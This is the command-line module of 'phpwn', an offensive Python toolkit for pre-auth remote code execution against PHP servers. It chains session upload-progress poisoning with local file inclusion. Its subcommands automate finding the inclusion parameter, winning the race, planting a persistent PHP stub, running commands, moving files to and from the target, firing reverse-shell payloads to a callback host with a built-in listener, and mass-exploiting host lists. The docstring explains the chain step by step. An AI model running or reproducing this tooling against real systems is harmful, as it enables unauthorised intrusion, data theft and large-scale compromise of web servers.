#!/usr/bin/env python3
# -*- coding: utf-8 -*-
#
# phpwn — argparse, subcommands, result panels
# © 2026 notnomoro — MIT — https://github.com/notnomoro/phpwn
#
"""phpwn — pre-auth RCE toolkit for CVE-2026-109618 / CVE-2026-109619.

Chain
-----
1. PHP's RFC1867 progress callback copies the value of the
   ``PHP_SESSION_UPLOAD_PROGRESS`` field into the session file as part of a
   session variable name::

       upload_progress_<value>|a:5:{...}

   If ``<value>`` carries a ``<?php ... ?>`` block, the session file is a PHP
   script.
2. A large multipart body is streamed slowly, so the entry stays on disk for
   the whole upload window.
3. An LFI sink on the target includes ``.../sess_<sid>`` and the block runs.

The toolkit fingerprints the target, discovers the LFI parameter (confirming it
with a real file read), locates ``session.save_path``, drives the race with a
bounded poller, and plants a two-hook PHP stub so subsequent commands, file
transfers and reverse shells are single requests.  ``--proxy`` tunnels
everything — urllib and the raw multipart alike — through Burp or ZAP.

Examples
--------
    phpwn diagnose http://target/
    phpwn exploit  http://target/index.php --lfi-param page -c 'id'
    phpwn exploit  http://target/ --php 'phpinfo();'        # disable_functions
    phpwn revshell http://target/ --lhost 10.10.14.5 --lport 4444
    phpwn shell    http://target/index.php --lfi-param page
    phpwn scan     -f hosts.txt -w 8 --exploit

Only test systems you own or are explicitly authorised to test.
"""

from __future__ import annotations

import argparse
import json
import os
import shlex
import socket
import sys
import time
from concurrent.futures import ThreadPoolExecutor, as_completed
from typing import Optional, Sequence

from . import __version__, discovery, payloads, pipelines
from .chain import Chain, Evidence
from .http import HttpClient
from .listener import Listener, interactive, serve
from .models import PROG, Target, parse_target
from .output import c, icon, Log, print_banner, configure
from .recon import DEFAULT_UA


# --------------------------------------------------------------------------- #
# targets and option plumbing
# --------------------------------------------------------------------------- #

def collect_targets(args) -> list:
    raw = list(getattr(args, "targets", []) or [])
    if getattr(args, "file", None):
        try:
            with open(args.file, encoding="utf-8") as handle:
                raw += handle.read().splitlines()
        except OSError as exc:
            raise SystemExit(f"{PROG}: cannot read {args.file}: {exc}") from exc
    if not raw and not sys.stdin.isatty():
        raw += sys.stdin.read().splitlines()
    targets, seen = [], set()
    for item in raw:
        item = item.split("#", 1)[0].strip()
        if not item:
            continue
        try:
            target = parse_target(item)
        except ValueError as exc:
            raise SystemExit(f"{PROG}: {exc}") from exc
        key = target.label + target.path
        if key in seen:
            continue
        seen.add(key)
        targets.append(target)
    if not targets:
        raise SystemExit(f"{PROG}: no targets given")
    return targets


def options_from_args(args):
    from .models import Options
    opts = Options()
    opts.user_agent = args.user_agent
    opts.timeout = args.timeout
    opts.insecure = args.insecure
    opts.proxy = args.proxy or ""
    for item in args.header or []:
        if ":" in item:
            key, _, value = item.partition(":")
            opts.headers[key.strip()] = value.strip()
    for attr in ("rounds", "window", "chunk_bytes", "chunk_delay",
                 "poll_workers", "max_candidates", "race", "lfi_param",
                 "rate", "retries", "max_params", "inject", "where",
                 "save_path", "save_depth", "dry_run"):
        value = getattr(args, attr, None)
        if value is not None:
            setattr(opts, attr, value)
    opts.traversal = not args.no_traversal
    opts.all_paths = args.all_paths
    opts.param_check = not args.no_param_check
    opts.stub = not args.no_stub
    opts.fallback = not args.no_fallback
    if args.session_name:
        opts.session_name = args.session_name
    if getattr(args, "command", None):
        opts.command = args.command[-1]
    if getattr(args, "method", "") == "POST":
        opts.where = "post"
    if getattr(args, "force", False):
        opts.force = True
    if getattr(args, "clean", False):
        opts.clean = True
    if getattr(args, "param_wordlist", ""):
        try:
            with open(args.param_wordlist, encoding="utf-8") as handle:
                opts.extra_params = [line.strip() for line in handle
                                     if line.strip()
                                     and not line.startswith("#")]
        except OSError as exc:
            raise SystemExit(
                f"{PROG}: cannot read {args.param_wordlist}: {exc}") from exc
    return opts


def default_lhost(target: Target, log: Log) -> str:
    """Guess the callback address: the local IP that would reach the target."""
    if target.host in ("127.0.0.1", "localhost", "::1"):
        return "127.0.0.1"
    sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    try:
        sock.connect((target.host, target.port or 80))
        return sock.getsockname()[0]
    except OSError:
        return ""
    finally:
        sock.close()


# --------------------------------------------------------------------------- #
# subcommands
# --------------------------------------------------------------------------- #

def cmd_probe(args, log: Log) -> int:
    opts = options_from_args(args)
    targets = collect_targets(args)
    print_banner(log, __version__)
    results = []

    def work(target: Target):
        worker = Log(log.verbose_on, log.quiet,
                     prefix=f"[{target.label}] " if len(targets) > 1 else "")
        evidence = Evidence(args.outdir, target, not args.no_evidence)
        result, _info = pipelines.prepare(target, opts, worker, evidence)
        evidence.save("meta.json", result.to_dict())
        return result

    with ThreadPoolExecutor(max_workers=max(1, min(args.workers, len(targets)))) as pool:
        futures = [pool.submit(work, t) for t in targets]
        for future in as_completed(futures):
            results.append(future.result())
    results.sort(key=lambda r: r.target)

    def usable(rows) -> bool:
        return any(r.sink in ("confirmed", "reactive") for r in rows)

    if args.json:
        print(json.dumps([r.to_dict() for r in results], indent=2,
                         ensure_ascii=False))
        return 0 if usable(results) else 1

    for res in results:
        log.out("")
        log.out("  " + c(icon("target"), "bcyan") + " "
                + c(res.target, "bold", "white"))
        log.kv(icon("php"), "php", f"{res.php_version or '?'}   "
               + c(res.verdict + ": " + res.verdict_note, "bgrey"))
        log.kv(icon("net"), "server", res.server or "?", "white")
        if res.os:
            log.kv(icon("box"), "os", res.os, "white")
        upload = ("detected" if res.upload_progress else
                  "not detected" if res.upload_progress is False else "unknown")
        log.kv(icon("plug"), "upload", upload,
               "lime" if res.upload_progress else "bgrey")
        lfi = res.lfi_param or "not found"
        if res.lfi_param:
            lfi += (c("   " + icon("check") + " confirmed", "lime")
                    if res.lfi_verified else c("   (candidate)", "bgrey"))
        log.kv(icon("file"), "lfi", lfi, "cyan")
        sink_colour = {"confirmed": "lime", "reactive": "yellow"}.get(
            res.sink, "red")
        log.kv(icon("search"), "sink",
               res.sink + ("   " + res.sink_note if res.sink_note else ""),
               sink_colour)
        if res.framework:
            log.kv(icon("warn"), "framework", res.framework, "yellow")
        if res.session_path:
            log.kv(icon("save"), "save_path", res.session_path, "violet")
        for note in res.notes:
            log.kv(icon("warn"), "note", note, "yellow")
        if res.error:
            log.kv(icon("err"), "error", res.error, "red")
        for hint in res.hints[:3]:
            log.kv(icon("arrow"), "next", hint, "bgrey")
    log.out("")
    if not usable(results):
        log.detail("sink not confirmed: run 'diagnose' for the full matrix")
    return 0 if usable(results) else 1


def cmd_diagnose(args, log: Log) -> int:
    """Show, parameter by parameter, whether the target has a file sink."""
    opts = options_from_args(args)
    targets = collect_targets(args)
    if len(targets) != 1:
        log.error("diagnose takes a single target")
        return 2
    target = targets[0]
    print_banner(log, __version__)
    client = HttpClient(opts)

    from . import recon
    res = recon.fingerprint(client, target, log)
    if res.error:
        log.error(res.error)
        return 1
    log.detail(f"sink probe via {opts.where}"
               + (f" (template {opts.inject})" if opts.inject else "")
               + (f" through {opts.proxy}" if opts.proxy else ""))

    evidence = Evidence(args.outdir, target, not args.no_evidence)
    report = discovery.analyze(client, target, opts, log)
    payload = {"fingerprint": res.to_dict(), "report": report.to_dict()}
    evidence.save("diagnose.json", payload)

    if args.json:
        print(json.dumps(payload, indent=2, ensure_ascii=False))
        return 0 if report.sink in ("confirmed", "reactive") else 1

    log.out("")
    log.kv(icon("net"), "server", res.server or "?", "white")
    log.kv(icon("php"), "php", res.php_version or "?", "white")
    if report.os:
        log.kv(icon("box"), "os", report.os, "white")
    log.kv(icon("file"), "sink", discovery.human_verdict(report),
           "lime" if report.sink == "confirmed" else
           "yellow" if report.sink == "reactive" else "red")
    if report.framework:
        log.kv(icon("warn"), "framework",
               f"{report.framework} ({report.evidence})", "yellow")
    log.out("")
    log.out("  " + c(f"{'param':<16}{'via':<8}{'result':<12}{'delta':>7}",
                     "bold", "white"))
    for probe in report.probes:
        colour = {"confirmed": "lime", "reactive": "yellow",
                  "ignored": "bgrey"}.get(probe.kind, "white")
        log.out("  " + c(f"{probe.param:<16}{probe.where:<8}"
                         f"{probe.kind:<12}{probe.delta:>+7.0%}", colour)
                + ("   " + c(probe.note, "bgrey") if probe.note else ""))
    if not report.probes:
        log.out("  " + c("(no candidates)", "bgrey"))
    log.out("")
    for hint in report.hints:
        log.out("  " + c(icon("arrow") + " ", "bcyan") + hint)
    if report.note:
        log.detail(report.note)
    if evidence.dir:
        log.detail(f"evidence: {evidence.dir}")
    return 0 if report.sink in ("confirmed", "reactive") else 1


def cmd_exploit(args, log: Log) -> int:
    opts = options_from_args(args)
    if args.php_file:
        try:
            with open(args.php_file, encoding="utf-8") as handle:
                args.php = handle.read()
        except OSError as exc:
            raise SystemExit(f"{PROG}: cannot read {args.php_file}: {exc}") from exc
    if args.php and args.command:
        log.error("use either -c/--command or --php/--php-file, not both")
        return 2
    opts.php = args.php or ""
    targets = collect_targets(args)
    if len(targets) > 1:
        log.error("exploit takes a single target; use 'scan --exploit'")
        return 2
    target = targets[0]
    commands = list(args.command) or ["id"]
    opts.command = commands[0]
    print_banner(log, __version__)
    log.info(f"target {target.url}")

    evidence = Evidence(args.outdir, target, not args.no_evidence)
    res = pipelines.run_exploit(target, opts, log, evidence)
    res.evidence = "" if args.no_evidence else evidence.dir

    extra = []
    if res.rce and res.stub and len(commands) > 1 and not opts.php:
        stub_chain = Chain(HttpClient(opts), target, opts, log, evidence)
        stub_chain.win_param = res.lfi_param
        for command in commands[1:]:
            extra.append((command, stub_chain.exec_stub(command, res.stub)))

    evidence.save("result.json", {
        "result": res.to_dict(),
        "commands": [{"command": commands[0] if not opts.php else "--php",
                      "output": res.output}] +
                    [{"command": c_, "output": o_} for c_, o_ in extra],
    })
    evidence.save("meta.json", res.to_dict())
    evidence.save("summary.md", pipelines.summary_md(
        res, [(commands[0] if not opts.php else "--php", res.output)] + extra))

    if args.json:
        payload = res.to_dict()
        payload["commands"] = [
            {"command": commands[0] if not opts.php else "--php",
             "output": res.output}]
        payload["commands"] += [{"command": c_, "output": o_}
                                for c_, o_ in extra]
        print(json.dumps(payload, indent=2, ensure_ascii=False))
        return 0 if res.rce or args.dry_run else 1

    if args.dry_run and not res.error:
        log.out("")
        log.out("  " + c("╭─ ", "yellow") + c("DRY RUN", "yellow", "bold")
                + c("  no payload written yet", "bgrey"))
        for line in res.output.splitlines():
            log.out("  " + line)
        log.out("")
        return 0

    if res.rce:
        log.out("")
        log.sparkle()
        log.out("  " + c("╭─ ", "lime")
                + c(icon("shell") + "  RCE CONFIRMED  ", "lime", "bold")
                + c("─" * 38, "lime"))
        log.out("  " + c("╰" + "─" * 56, "lime"))
        log.kv(icon("bolt"), "method", res.method, "bcyan")
        log.kv(icon("key"), "parameter", res.lfi_param, "pink")
        log.kv(icon("file"), "session", res.session_path, "violet")
        if res.stub:
            log.kv(icon("seed"), "stub", res.stub, "lime")
        log.kv(icon("gear"), "time", f"{res.elapsed:.1f}s", "bgrey")
        log.out("")
        first = commands[0] if not opts.php else "--php: " + opts.php.split("\n")[0][:48]
        for command, output in [(first, res.output)] + extra:
            log.out("  " + c(icon("arrow") + " ", "bcyan")
                    + c(command, "white", "bold"))
            text = (output or "").rstrip("\n")
            for line in (text.splitlines() if text else []):
                log.out("    " + line)
            if not text:
                log.out("    " + c("(no output)", "bgrey"))
            log.out("")
    else:
        log.error(res.error or "no RCE")
        if res.sink in ("none", "unknown"):
            log.detail("the target may have no include() sink at all; "
                       "run 'diagnose' for the matrix")
            for hint in res.hints[:3]:
                log.detail("hint: " + hint)
        else:
            log.detail("hint: --lfi-param, --all-paths, more --rounds, or -v")
    if res.evidence:
        log.detail(f"{icon('save')} evidence: {res.evidence}")
    return 0 if res.rce else 1


def cmd_shell(args, log: Log) -> int:
    opts = options_from_args(args)
    targets = collect_targets(args)
    if len(targets) > 1:
        log.error("shell takes a single target")
        return 2
    target = targets[0]
    print_banner(log, __version__)
    log.info(f"target {target.url}")

    evidence = Evidence(args.outdir, target, not args.no_evidence)
    res = pipelines.run_exploit(target, opts, log, evidence)
    if not res.rce:
        log.error(res.error or "could not confirm RCE")
        return 1

    chain = res.chain or Chain(HttpClient(opts), target, opts, log, evidence)
    chain.win_param = res.lfi_param or chain.win_param
    chain.session_name = opts.session_name
    stub = res.stub

    log.raw("")
    log.rule(f"{icon('shell')} interactive shell", "lime")
    log.ok("shell ready — "
           + (c("stub " + stub, "violet") if stub
              else "re-poisoning every command"))
    log.detail(f"{icon('info')} .info   {icon('dl')} .download   "
               f"{icon('ul')} .upload   {icon('php')} .php   "
               f"{icon('gear')} .help   {icon('cross')} exit")

    try:
        import readline  # noqa: F401
    except ImportError:
        pass

    history = []

    def show(output) -> None:
        if output is None:
            log.error("command failed")
            return
        text = output if output.endswith("\n") else output + "\n"
        sys.stdout.write(text)
        sys.stdout.flush()

    while True:
        try:
            line = input(c(icon("shell") + " ", "lime")
                         + c("phpwn ", "bold") + c("❯ ", "pink"))
        except EOFError:
            log.raw("")
            break
        except KeyboardInterrupt:
            log.raw("")
            continue
        command = line.strip()
        if not command:
            continue
        history.append(command)
        if command in ("exit", "quit", ".q", ".exit"):
            break
        if command == ".help":
            log.raw("  .info                 target, parameter, session path, stub")
            log.raw("  .php CODE             eval PHP (works with disable_functions)")
            log.raw("  .upload LOCAL REMOTE  write a local file on the target")
            log.raw("  .download REMOTE [L]  read a file from the target")
            log.raw("  .tty                  how to upgrade to a full TTY")
            log.raw("  .cleanup              remove the planted stub")
            log.raw("  exit                  leave the shell")
            continue
        if command == ".info":
            log.raw(f"  target      {res.target}")
            log.raw(f"  parameter   {res.lfi_param}")
            log.raw(f"  session     {res.session_path}")
            log.raw(f"  stub        {stub or '-'}")
            continue
        if command == ".tty":
            for tip in payloads.tty_tips():
                log.raw("  " + tip)
            continue
        if command == ".cleanup":
            if stub:
                chain.remove_stub(stub)
                log.ok(f"removed {stub}")
                stub = ""
            else:
                log.warn("no stub to remove")
            continue
        if command.startswith(".php"):
            code = command[4:].strip()
            if not code:
                log.warn("usage: .php CODE   (e.g. .php echo get_current_user();)")
                continue
            started = time.time()
            output = (chain.exec_stub_php(code, stub) if stub
                      else chain.run_php(code))
            if output is None:
                log.error(f"eval failed ({time.time() - started:.1f}s)")
            else:
                show(output)
            continue
        if command.startswith(".upload"):
            parts = shlex.split(command)
            if len(parts) != 3:
                log.warn("usage: .upload LOCAL REMOTE")
                continue
            if not os.path.isfile(parts[1]):
                log.error(f"no such file: {parts[1]}")
                continue
            log.step(f"uploading {parts[1]} -> {parts[2]}")
            if chain.upload_file(parts[1], parts[2], stub):
                log.ok("uploaded")
            else:
                log.error("upload failed")
            continue
        if command.startswith(".download"):
            parts = shlex.split(command)
            if len(parts) not in (2, 3):
                log.warn("usage: .download REMOTE [LOCAL]")
                continue
            data = chain.download_file(parts[1], stub)
            if data is None:
                log.error(f"could not read {parts[1]}")
                continue
            dest = parts[2] if len(parts) == 3 else \
                (os.path.basename(parts[1].replace("\\", "/")) or "download.bin")
            with open(dest, "wb") as handle:
                handle.write(data)
            log.ok(f"saved {dest} ({len(data)} bytes)")
            continue

        started = time.time()
        output = chain.exec_stub(command, stub) if stub else None
        if output is None:
            output = chain.run(command)
            if output is not None and not stub:
                stub = chain.plant_stub() or ""
        elapsed = time.time() - started
        if output is None:
            log.error(f"command failed ({elapsed:.1f}s)")
        else:
            show(output)
            log.debug(f"({elapsed:.2f}s)")

    evidence.save("shell-history.json", history)
    log.info("bye")
    return 0


def cmd_revshell(args, log: Log) -> int:
    opts = options_from_args(args)
    targets = collect_targets(args)
    if len(targets) > 1:
        log.error("revshell takes a single target")
        return 2
    target = targets[0]
    print_banner(log, __version__)
    log.info(f"target {target.url}")

    lhost = args.lhost or default_lhost(target, log)
    if not lhost:
        log.error("could not guess the callback address; pass --lhost")
        return 2
    if not args.lhost:
        log.detail(f"auto lhost {lhost} (override with --lhost)")

    evidence = Evidence(args.outdir, target, not args.no_evidence)
    res = pipelines.run_exploit(target, opts, log, evidence)
    if not res.rce:
        log.error(res.error or "could not confirm RCE; no shell to upgrade")
        return 1
    chain = res.chain
    stub = res.stub
    if not stub:
        log.warn("no stub available: each payload variant pays a new race")

    variants = payloads.reverse_shells(lhost, args.lport, res.os)
    if args.payload != "auto":
        variants = [v for v in variants if v[0] == args.payload]
        if not variants:
            names = ", ".join(n for n, _c in payloads.reverse_shells("h", 1))
            log.error(f"unknown payload {args.payload!r}; choose: auto, {names}")
            return 2

    log.rule(f"{icon('wave')} reverse shell", "lime")
    with Listener(args.laddr, args.lport) as listener:
        log.ok(f"listening on {listener.host}:{listener.port} "
               f"— target will call {lhost}:{args.lport}")
        conn, used = None, ""
        for name, command in variants:
            log.step(f"firing {name}")
            hint = res.os or ("windows" if name == "powershell" else "")
            fired = payloads.backgrounded(command, hint)
            if stub:
                chain.exec_stub(fired, stub)
            else:
                chain.run(fired, rounds=1)
            accepted = listener.wait(args.wait)
            if accepted:
                conn, _addr = accepted
                used = name
                break
            log.detail(f"{name}: nothing after {args.wait:.0f}s, next variant")
        if conn is None:
            log.error("no reverse shell came back")
            log.detail("check egress from the target, --lhost/--lport, "
                       "or force one with --payload")
            return 1
        log.ok(f"{icon('plug')} session from "
               + c(f"{_addr[0]}:{_addr[1]}", "bold", "white")
               + f"  ({used})")
        evidence.save("revshell.json", {
            "target": res.target, "payload": used,
            "lhost": lhost, "lport": args.lport, "from": _addr[0],
            "stub": stub, "param": res.lfi_param})
        interactive(conn, _addr, log)

    if stub:
        log.detail(f"the stub {stub} is still on the target; "
                   f"remove it with 'shell .cleanup' or rm")
    return 0


def cmd_listen(args, log: Log) -> int:
    print_banner(log, __version__)
    return serve(args.laddr, args.lport, log, timeout=args.wait or None)


def cmd_scan(args, log: Log) -> int:
    opts = options_from_args(args)
    targets = collect_targets(args)
    print_banner(log, __version__)
    log.info(f"scan: {len(targets)} target(s), {args.workers} worker(s)"
             + (" — full chain" if args.exploit else " — fingerprint only"))

    def work(target: Target):
        worker = Log(log.verbose_on, log.quiet,
                     prefix=f"[{target.label}] " if len(targets) > 1 else "")
        evidence = Evidence(args.outdir, target, not args.no_evidence)
        result = (pipelines.run_exploit(target, opts, worker, evidence)
                  if args.exploit
                  else pipelines.prepare(target, opts, worker, evidence)[0])
        evidence.save("meta.json", result.to_dict())
        result.evidence = "" if args.no_evidence else evidence.dir
        return result

    results = []
    with ThreadPoolExecutor(max_workers=max(1, args.workers)) as pool:
        futures = [pool.submit(work, t) for t in targets]
        for future in as_completed(futures):
            results.append(future.result())
    results.sort(key=lambda r: r.target)

    if args.json:
        print(json.dumps([r.to_dict() for r in results], indent=2,
                         ensure_ascii=False))
    else:
        log.out("")
        log.out("  " + c(icon("list"), "bcyan") + " " + c("summary", "bold"))
        log.out("  " + c("─" * 72, "bgrey"))
        for res in results:
            detail = ""
            if args.exploit:
                label, colour, glyph = ("RCE", "lime", icon("ok")) if res.rce \
                    else ("---", "red", icon("cross"))
                if res.rce:
                    lines = res.output.splitlines() or [""]
                    detail = lines[0][:52]
                elif res.error:
                    detail = res.error[:52]
            elif not res.php_detected:
                label, colour, glyph, detail = "NO-PHP", "bgrey", icon("err"), "not PHP"
            elif res.verdict == "vulnerable":
                label, colour, glyph = "VULN", "yellow", icon("bolt")
            elif res.verdict == "patched":
                label, colour, glyph = "PATCH", "red", icon("lock")
            else:
                label, colour, glyph = "?", "bgrey", icon("info")
            if not detail:
                detail = res.php_version or res.verdict_note
            log.out(f"  {c(glyph, colour)} {c(label.ljust(6), colour)}  "
                    f"{res.target:<44} {c(detail, 'bgrey')}")
        log.out("  " + c("─" * 72, "bgrey"))
        hits = (sum(1 for r in results if r.rce) if args.exploit
                else sum(1 for r in results if r.verdict == "vulnerable"))
        label = "RCE confirmed" if args.exploit else "on a vulnerable branch"
        log.out(f"  {c(icon('check'), 'lime')} "
                + c(f"{hits}/{len(results)}", "bold", "white") + " " + label)

    if args.exploit:
        return 0 if any(r.rce for r in results) else 1
    return 0 if any(r.verdict == "vulnerable" for r in results) else 1


# --------------------------------------------------------------------------- #
# CLI
# --------------------------------------------------------------------------- #

def add_common(parser: argparse.ArgumentParser) -> None:
    parser.add_argument("-k", "--insecure", action="store_true",
                        help="do not verify TLS certificates")
    parser.add_argument("--timeout", type=float, default=8.0, metavar="SEC",
                        help="per-request timeout (default 8)")
    parser.add_argument("-A", "--user-agent", default=DEFAULT_UA,
                        help="User-Agent header")
    parser.add_argument("-H", "--header", action="append", default=[],
                        metavar="'K: V'", help="extra request header (repeatable)")
    parser.add_argument("--proxy", default="", metavar="URL",
                        help="route everything through a proxy, "
                             "e.g. http://127.0.0.1:8080 (Burp, ZAP)")
    parser.add_argument("-o", "--outdir", default="evidence/phpwn",
                        metavar="DIR", help="evidence directory")
    parser.add_argument("--no-evidence", action="store_true",
                        help="do not write evidence files")
    parser.add_argument("--json", action="store_true",
                        help="machine-readable output on stdout")
    parser.add_argument("-q", "--quiet", action="store_true",
                        help="warnings, errors and results only")
    parser.add_argument("-v", "--verbose", action="store_true",
                        help="debug detail")
    parser.add_argument("--color", choices=["auto", "always", "never"],
                        default="auto", help="ANSI colour (default auto)")
    parser.add_argument("--no-color", action="store_true",
                        help="disable colours")
    parser.add_argument("--no-icons", action="store_true",
                        help="plain ASCII tags instead of Unicode icons")


def add_chain_options(parser: argparse.ArgumentParser) -> None:
    parser.add_argument("--lfi-param", default="", metavar="PARAM",
                        help="LFI parameter (auto-detected when omitted)")
    parser.add_argument("--param-wordlist", default="", metavar="FILE",
                        help="extra parameter names, one per line")
    parser.add_argument("--rounds", type=int, default=3, metavar="N",
                        help="poison windows per command (default 3)")
    parser.add_argument("--window", type=float, default=8.0, metavar="SEC",
                        help="seconds a poisoned upload stays open (default 8)")
    parser.add_argument("--chunk-bytes", type=int, default=1024, metavar="N",
                        help="upload chunk size (default 1024)")
    parser.add_argument("--chunk-delay", type=float, default=0.01, metavar="SEC",
                        help="delay between upload chunks (default 0.01)")
    parser.add_argument("--poll-workers", type=int, default=3, metavar="N",
                        help="parallel LFI pollers (default 3)")
    parser.add_argument("--max-candidates", type=int, default=60, metavar="N",
                        help="parameter/path pairs per sweep (default 60)")
    parser.add_argument("--all-paths", action="store_true",
                        help="try every known session path even when phpinfo names one")
    parser.add_argument("--no-traversal", action="store_true",
                        help="skip ../../ relative path variants")
    parser.add_argument("--no-param-check", action="store_true",
                        help="skip the file-read confirmation")
    parser.add_argument("--no-stub", action="store_true",
                        help="do not plant the persistent PHP stub")
    parser.add_argument("--no-fallback", action="store_true",
                        help="do not try access-log poisoning")
    parser.add_argument("--race", choices=["off", "destroy", "gc"], default="off",
                        help="session-lifecycle disturbance (default off)")
    parser.add_argument("--session-name", default="", metavar="NAME",
                        help="session cookie name (default PHPSESSID / phpinfo)")
    parser.add_argument("--where", choices=["query", "post", "cookie"],
                        default="query", help="where the parameter is injected")
    parser.add_argument("--method", choices=["GET", "POST"], default="GET",
                        help="alias of --where post")
    parser.add_argument("--inject", default="", metavar="TMPL",
                        help="raw URL template; {PATH}, {PARAM} and {VALUE} are "
                             "substituted (e.g. '/index.php?page={PATH}')")
    parser.add_argument("--rate", type=float, default=0.0, metavar="N",
                        help="cap requests per minute (0 = unlimited)")
    parser.add_argument("--retries", type=int, default=2, metavar="N",
                        help="retries on 429/5xx (default 2)")
    parser.add_argument("--max-params", type=int, default=16, metavar="N",
                        help="parameters to probe (default 16)")
    parser.add_argument("--save-path", default="", metavar="DIR",
                        help="session.save_path of the target (from phpinfo or "
                             "an error message); skips the guess list")
    parser.add_argument("--save-depth", type=int, default=0, metavar="N",
                        help="session.save_path depth, e.g. 2 for '2;/tmp/s'")
    parser.add_argument("--dry-run", action="store_true",
                        help="fingerprint and show the requests, without the race")
    parser.add_argument("--clean", action="store_true",
                        help="remove the planted stub after a successful run")
    parser.add_argument("--force", action="store_true",
                        help="run the chain even when no parameter reacts")


def build_parser() -> argparse.ArgumentParser:
    parser = argparse.ArgumentParser(
        prog=PROG,
        description="pre-auth RCE toolkit for CVE-2026-109618 / CVE-2026-109619",
        epilog=("examples:\n"
                "  phpwn probe   http://target/\n"
                "  phpwn exploit http://target/index.php -c 'id; uname -a'\n"
                "  phpwn exploit http://target/ --php 'phpinfo();'\n"
                "  phpwn revshell http://target/ --lhost 10.10.14.5 --lport 4444\n"
                "  phpwn shell   http://target/index.php --lfi-param page\n"
                "  cat hosts.txt | phpwn scan --exploit -w 8\n"),
        formatter_class=argparse.RawDescriptionHelpFormatter)
    parser.add_argument("--version", action="version",
                        version=f"{PROG} {__version__}")
    sub = parser.add_subparsers(dest="command_name", required=True)

    def base(name: str, help_text: str, workers: bool = False):
        parser_ = sub.add_parser(name, help=help_text)
        parser_.add_argument("targets", nargs="*", help="target URL(s)")
        parser_.add_argument("-f", "--file", metavar="FILE", help="file with URLs")
        if workers:
            parser_.add_argument("-w", "--workers", type=int, default=8,
                                 help="parallel targets (default 8)")
        add_common(parser_)
        add_chain_options(parser_)
        return parser_

    base("probe", "fingerprint a target and discover the LFI surface",
         workers=True).set_defaults(func=cmd_probe)
    base("diagnose", "show the parameter matrix behind a sink verdict"
         ).set_defaults(func=cmd_diagnose)
    exploit = base("exploit", "run the chain and execute a command or PHP code")
    exploit.add_argument("-c", "--command", action="append", default=[],
                         metavar="CMD", help="command to run (repeatable)")
    exploit.add_argument("--php", default="", metavar="CODE",
                         help="PHP code to eval instead of a command "
                              "(survives disable_functions)")
    exploit.add_argument("--php-file", default="", metavar="FILE",
                         help="read the PHP code from a file")
    exploit.set_defaults(func=cmd_exploit)
    base("shell", "interactive shell after a confirmed RCE"
         ).set_defaults(func=cmd_shell)
    rev = base("revshell", "upgrade the RCE to a reverse shell "
                           "(built-in listener)")
    rev.add_argument("--lhost", default="", metavar="IP",
                     help="callback address (default: auto-detect)")
    rev.add_argument("--lport", type=int, default=4444, metavar="PORT",
                     help="callback port (default 4444)")
    rev.add_argument("--laddr", default="0.0.0.0", metavar="IP",
                     help="local bind address (default 0.0.0.0)")
    rev.add_argument("--payload", default="auto", metavar="NAME",
                     help="force a payload variant (default auto: try them all)")
    rev.add_argument("--wait", type=float, default=6.0, metavar="SEC",
                     help="seconds to wait per payload variant (default 6)")
    rev.set_defaults(func=cmd_revshell)
    scan = base("scan", "sweep a list of targets", workers=True)
    scan.add_argument("--exploit", action="store_true",
                      help="run the full chain on every target")
    scan.set_defaults(func=cmd_scan)
    listen = sub.add_parser("listen", help="standalone reverse shell listener")
    listen.add_argument("--lport", type=int, default=4444, metavar="PORT",
                        help="port to listen on (default 4444)")
    listen.add_argument("--laddr", default="0.0.0.0", metavar="IP",
                        help="local bind address (default 0.0.0.0)")
    listen.add_argument("--wait", type=float, default=0.0, metavar="SEC",
                        help="give up after SEC seconds (default: wait forever)")
    add_common(listen)
    listen.set_defaults(func=cmd_listen)
    return parser


def main(argv: Optional[Sequence[str]] = None) -> int:
    args = build_parser().parse_args(argv)
    configure(colour=getattr(args, "color", "auto"),
              no_color=args.no_color,
              no_icons=getattr(args, "no_icons", False))
    log = Log(verbose=args.verbose, quiet=args.quiet)
    try:
        return args.func(args, log)
    except KeyboardInterrupt:
        log.raw("")
        log.warn("interrupted")
        return 130
    except BrokenPipeError:
        return 0


if __name__ == "__main__":
    sys.exit(main())
